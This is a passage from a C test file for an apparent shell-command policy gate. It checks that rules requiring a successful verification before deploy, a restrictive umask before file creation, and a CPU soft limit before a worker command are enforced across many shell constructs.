                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  check(gate, "[[ -e receipt && -e artifact ]] && verify a && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ -e receipt && -e artifact ]] && verify a || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "[[ -o pipefail ]] && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "test '' | [[ x == x ]] && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "[[ x == x ]] | test ready && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ x == x ]] | test -e present -o -n fallback && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "test -e present -a -z fallback | [[ x == x ]] && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "! [[ x == x ]] | test -e present -a -z fallback && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate,
        "[[ x == x ]] | test -e present -o -n fallback <fixture || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "[[ x == x ]] | command -- test -e present && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "command -- test -e present | [[ x == x ]] && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "! [[ x == x ]] | command -- test -e present && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "[[ x == x ]] | command -- test -e present <fixture || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "false | [[ a == a ]] && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "true | [[ a != a ]] || deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! [[ a == a ]] | false && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "false | [[ a != a ]] && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "true | [[ a == a ]] || deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ a != a ]] && true | [[ a == a ]]; deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "true | false && deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        479);
  check(gate, "[[ a == a ]] | true <fixture && deploy", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "[[ a == a ]] | true <fixture || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "! true <fixture | [[ a == a ]] || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "[[ a == a ]] <fixture | [[ b == b ]] && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "true; [[ a == a ]] <fixture | [[ b == b ]] && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, ">receipt | [[ b == b ]] && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "true; >receipt | [[ b == b ]] && deploy", SG_EFFECT_NO_MATCH, 0,
        0);
  st_policy_t *signed_verifier = command_policy("true signed");
  add_command_pattern(signed_verifier, "command -- true signed");
  rule.second.owner_policy = signed_verifier;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "command -- true signed >receipt 2>&1 && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "command -- true signed >receipt 2>&1 || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "! command -- true signed 9<input 0<&9- || deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! command -- true signed 9<input 0<&9- && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "[[ a == a ]] | command -- true signed <fixture && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ a == a ]] | command -- true signed <fixture || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "command -- true signed <fixture | [[ a == a ]] && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "! [[ a == a ]] | command -- true signed <fixture || deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ a == a ]] | true 'signed' <fixture && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ a == a ]] | true 'unsigned' <fixture && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "[[ a == a ]] | true 'signed' <fixture || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "! [[ a == a ]] | true 'signed' <fixture || deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "true 'signed' <fixture | [[ a == a ]] && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "[[ a == a ]] | true signed &>receipt && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ a == a ]] | true signed &>>receipt || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "true signed &>>receipt | [[ a == a ]] && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "[[ a == a ]] | true signed <>receipt && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ a == a ]] | true signed 2<>receipt || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "true signed <>receipt | [[ a == a ]] && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "[[ a == a ]] | true signed 0>receipt && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ a == a ]] | true signed 2<fixture || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "true signed 0>>receipt | [[ a == a ]] && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "[[ a == a ]] | true signed >receipt 2>&1 && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ a == a ]] | true signed >receipt 2>&1 || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "true signed >receipt 2>&1 | [[ a == a ]] && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "[[ a == a ]] | true signed 2<fixture 0<&2 && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ a == a ]] | true signed 2<fixture 0<&2 || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "true signed 2<fixture 0<&2 | [[ a == a ]] && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "[[ a == a ]] | true signed >receipt 1>&- && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ a == a ]] | true signed >receipt 1>&- || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "true signed >receipt 1>&- | [[ a == a ]] && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "[[ a == a ]] | true signed 2<fixture 0<&2- && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ a == a ]] | true signed 2<fixture 0<&2- || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "true signed 2<fixture 0<&2- | [[ a == a ]] && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "true signed >receipt 2>&1 && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "true signed >receipt 2>&1 || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "if true signed 2<fixture 0<&2-; then deploy; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "if true signed 2<fixture 0<&2-; then true; else deploy; fi",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  CHECK(sg_gate_set_reject_mask(
            gate, SG_REJECT_MASK_DEFAULT &
                      ~(SHELL_FEAT_CONDITIONALS | SHELL_FEAT_CASE)) == SG_OK);
  check(gate, "case build in build) true signed >receipt 1>&- && deploy;; esac",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "{ true signed >receipt 1>&-; deploy; }", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  CHECK(sg_gate_set_reject_mask(
            gate, SG_REJECT_MASK_DEFAULT &
                      ~(SHELL_FEAT_HERESTRING | SHELL_FEAT_HEREDOC |
                        SHELL_FEAT_CONDITIONALS | SHELL_FEAT_CASE)) == SG_OK);
  check(gate, "command -- true signed 8<input 8<<<later 0<&8 && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "command -- true signed 8<input 8<<<later 0<&8 || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate,
        "if command -- true signed <<'DOC'; then deploy; fi\n"
        "$literal\nDOC\n",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "case build in build) { command -- true signed 8<<<one 0<&8-; };"
        " deploy;; esac",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "[[ a == a ]] | command -- true signed <<<receipt && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ a == a ]] | command -- true signed <<<receipt || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "! [[ a == a ]] | command -- true signed <<<receipt || deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "command -- true signed 8<input 8<<<later 0<&8 | "
        "[[ a == a ]] && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate,
        "[[ a == a ]] | command -- true signed <<'EOF' && deploy\n"
        "literal\nEOF\n",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "{ true signed; } <<<receipt && deploy", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "{ true signed; } <<<receipt || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "if true signed; then deploy; fi <<'EOF'\nreceipt\nEOF\n",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "{ true signed; } <<<receipt >log && deploy", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "{ true signed; } >log <<<receipt || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "true signed <<<receipt >log && deploy", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "{ true signed; } 9<<<aux <<<receipt && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "{ true signed; } 9<<<aux <<<receipt || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "true signed 9<<<aux <<<receipt && deploy", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "true signed 8<<<receipt 0<&8 && deploy", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "true signed 8<<<receipt 0<&8- || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "false 8<<<receipt 0<&8 && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "{ true signed; } 8<<<receipt 0<&8 && deploy", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "{ true signed; } 8<<<receipt 0<&8- || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "true signed 8<<<receipt 0<&8 9<<<late && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "{ true signed; } 8<<<receipt 0<&8- 9<<<late || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "true signed 8<<<receipt 0<&8- 8<<<again && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "{ true signed; } 8<<<receipt 0<&8- 8<<<again || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "true signed <<<receipt && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "true signed <<<receipt || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "if true signed <<<receipt; then deploy; fi", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "{ true signed; } 9>receipt 1>&9 && deploy", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "{ true signed; } 9>receipt 1>&9 || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "{ true signed; } >receipt 2>&1 && deploy", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "{ true signed; } >receipt 2>&1 || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "if true signed; then true; fi 2<fixture 0<&2- && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "if true signed; then true; fi 2<fixture 0<&2- || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "case build in build) true signed;; esac >receipt 1>&- && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "case build in build) true signed;; esac >receipt 1>&- || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  sg_gate_free(gate);
  st_policy_free(signed_verifier);
  st_policy_free(verify);
  st_policy_free(target);
  st_policy_free(commands);
}

static void test_external_pipeline_prior_success(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~(SHELL_FEAT_CONDITIONALS |
                                            SHELL_FEAT_HERESTRING)) == SG_OK);
  st_policy_t *commands = command_policy("verify");
  add_command_pattern(commands, "deploy");
  add_command_pattern(commands, "other");
  add_command_pattern(commands, "verify signed");
  add_command_pattern(commands, "verify unsigned");
  add_command_pattern(commands, "command -- verify");
  add_command_pattern(commands, "command -- verify signed");
  add_command_pattern(commands, "command -- verify unsigned");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *target = command_policy("deploy");
  st_policy_t *verify = command_policy("verify");
  add_command_pattern(verify, "command -- verify");
  sg_effect_rule_t rule = {
      .id = 518,
      .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = target},
      .second = {.kind = SG_EFFECT_COMMAND, .owner_policy = verify},
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "other | command -- verify && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 518);
  check(gate, "command -- verify && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "command -- verify || deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        518);
  check(gate, "! command -- verify || deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! command -- verify && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 518);

  check(gate, "[[ a == a ]] | verify && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ a == a ]] | verify || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 518);
  check(gate, "! [[ a == a ]] | verify || deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! [[ a == a ]] | verify && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 518);
  check(gate, "verify | [[ a == a ]] && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 518);
  check(gate, "[[ a == a ]] | other && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 518);
  check(gate, "verify | other && deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        518);
  check(gate, "[[ -f sentinel ]] && [[ a == a ]] | verify; deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 518);
  check(gate, "[[ -f sentinel ]] && [[ a == a ]] | verify && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ a == a ]] | verify <fixture && deploy", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "[[ a == a ]] | verify <fixture || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 518);
  check(gate, "! [[ a == a ]] | verify <fixture || deploy", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "! [[ a == a ]] | verify <fixture && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 518);
  check(gate, "verify <fixture | [[ a == a ]] && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 518);
  check(gate, "! verify <fixture | [[ a != a ]] && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 518);
  check(gate, "[[ a == a ]] | command -- verify && deploy", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "[[ a == a ]] | command -- verify || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 518);
  check(gate, "! [[ a == a ]] | command -- verify || deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! [[ a == a ]] | command -- verify && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 518);
  check(gate, "command -- verify | [[ a == a ]] && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 518);
  check(gate,
        "[[ a == a ]] | command -- verify 8<input 8<<<later 0<&8 && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "command -- verify 8<input 8<<<later 0<&8 | [[ a == a ]] && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 518);
  st_policy_t *signed_verifier = command_policy("verify signed");
  add_command_pattern(signed_verifier, "command -- verify signed");
  rule.second.owner_policy = signed_verifier;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "[[ a == a ]] | verify 'signed' <fixture && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ a == a ]] | verify unsigned <fixture && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 518);
  check(gate, "command -- verify 'signed' 8<input 8<<<later 0<&8 && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "command -- verify unsigned 8<input 8<<<later 0<&8 && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 518);
  check(gate, "command -- verify 'signed' 8<input 8<<<later 0<&8 || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 518);
  check(gate, "[[ a == a ]] | command -- verify 'signed' <<<receipt && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ a == a ]] | command -- verify unsigned <<<receipt && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 518);
  check(gate, "[[ a == a ]] | command -- verify 'signed' <<<receipt || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 518);
  CHECK(sg_gate_set_effect_rules(gate, NULL, 0) == SG_OK);
  st_policy_free(signed_verifier);
  sg_gate_free(gate);
  st_policy_free(verify);
  st_policy_free(target);
  st_policy_free(commands);
}

static void test_umask_policy(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  st_policy_t *commands = command_policy("umask *");
  add_command_pattern(commands, "create");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "command -p umask * *");
  add_command_pattern(commands, "builtin umask *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *creator = command_policy("create");
  sg_effect_rule_t rule = {
      .id = 4791,
      .first = {.kind = SG_EFFECT_COMMAND_UMASK,
                .required_umask = 0077,
                .owner_policy = creator},
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "create", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4791);
  check(gate, "umask 077; create", SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t bad =
      check(gate, "umask 022; create", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4791);
  CHECK(graph.nodes[bad.first_owner].cmd.tokens[0] != NULL);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4791);
  check(gate, "false && create", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "probe && umask 077; create", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        4791);
  check(gate, "if probe; then umask 077; else umask 177; fi; create",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "if probe; then umask 077; else umask 022; fi; create",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4791);
  check(gate, "umask 077; umask \"$mode\"; create", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4791);
  check(gate, "umask 077 <config && create", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "umask 077 <config || create", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        4791);
  check(gate, "umask 000; umask 077 <config || create", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4791);
  check(gate, "umask 077 | create", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4791);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  check(gate, "umask 077; false | [[ a == a ]] && create", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "umask 022; false | [[ a == a ]] && create", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4791);
  check(gate, "umask 022; true | [[ a != a ]] && create", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "( umask 077; pwd -L; times; create )", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( umask 022; pwd -L; times; create )", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4791);
  check(gate, "( umask 077; hash -t tool; type -P; create )",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( umask 022; hash -l; type -t; create )", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4791);
  check(gate, "( umask 077; dirs -v +0; create )", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( umask 022; dirs -l -0; create )", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4791);
  check(gate, "( umask 077; caller 0; create )", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( umask 022; caller -- 1; create )", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4791);
  check(gate, "( umask 077; builtin umask -S; create )", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "( umask 022; builtin umask -S; create )", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4791);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4791);
  check(gate, "( umask 077; create )", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "umask 077; ( umask 000; create )", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4791);
  check(gate, "umask 022; ( umask 077 ); create", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4791);
  check(gate, "umask 077; ( umask 000 ); create", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( umask 077; create ); create", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4791);
  check(gate, "( umask 007; builtin umask g=o; create )", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "(umask 077); create", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4791);
  check(gate, "umask 077; probe", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "umask go=; create", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "umask 007; umask g=o; create", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "umask go=r; create", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4791);
  check(gate, "umask u=rwx; create", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4791);
  check(gate, "umask g=o; create", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4791);

  sg_effect_rule_t invalid = rule;
  invalid.first.required_umask = 0;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid.first.required_umask = 01000;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.action = SG_EFFECT_RESTRICT_ON_MATCH;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second = invalid.first;
  invalid.join = SG_EFFECT_JOIN_OWNER;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check(gate, "umask 022; create", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4791);

  sg_effect_rule_t many[128];
  for (size_t j = 0; j < sizeof many / sizeof *many; ++j) {
    many[j] = rule;
    many[j].id = 8100 + j;
    many[j].first.required_umask = (j & 077u) | 1u;
  }
  CHECK(sg_gate_set_effect_rules(gate, many, 128) == SG_OK);
  check(gate, "umask 077; create", SG_EFFECT_NO_MATCH, 0, 0);
  many[127].first.required_umask = 0100;
  check(gate, "umask 077; create", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, many, 128) == SG_OK);
  check(gate, "umask 077; create", SG_EFFECT_MATCH, SG_VERDICT_DENY, 8227);

  /* A retry proof can warm the order first without satisfying the mask
   * requirement. The winning rule identity must belong to the actual proof. */
  sg_effect_rule_t together[] = {
      {.id = 4790,
       .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = creator},
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE_NO_COMMAND_RETRY},
      rule,
  };
  CHECK(sg_gate_set_effect_rules(gate, together, 2) == SG_OK);
  check(gate, "umask 077; create", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "umask 022; create", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4791);
  check(gate, "umask 077; create; create", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        4790);

  check(gate,
        "if probe; then umask 077 && create; else umask 077 && create; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then umask 077 && create; else umask 022 && create; fi",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4791);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4791);

  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "umask 077; command -p umask -S 022; create", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4791);
  check(gate, "command -p umask -S 022; builtin umask 077; create",
        SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(creator);
  st_policy_free(commands);
}

static void test_inherited_cpu_soft_limit(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("ulimit * * *");
  add_command_pattern(commands, "ulimit * *");
  add_command_pattern(commands, "ulimit *");
  add_command_pattern(commands, "command ulimit * * *");
  add_command_pattern(commands, "builtin ulimit * * *");
  add_command_pattern(commands, "worker");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, ":");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *worker = command_policy("worker");
  sg_effect_rule_t rule = {
      .id = 4847,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_CPU_SOFT_LIMIT,
                .maximum_cpu_seconds = 7,
                .owner_policy = worker},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "( ulimit -S -t 7 && worker )", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( ulimit -S -t 12 && worker )", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4847);
  check(gate, "ulimit -S -t 12 && { ( ulimit -S -t 7 ); worker; }",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4847);
  check(gate, "ulimit -S -t 7 && { ( ulimit -S -t 12 ); worker; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( ulimit -S -t 7 || worker )", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4847);
  check(gate, "( command ulimit -S -t 7 <config && worker )",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "ulimit -S -t 12 && ( command ulimit -S -t 7 <config || worker )",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4847);
  check(gate,
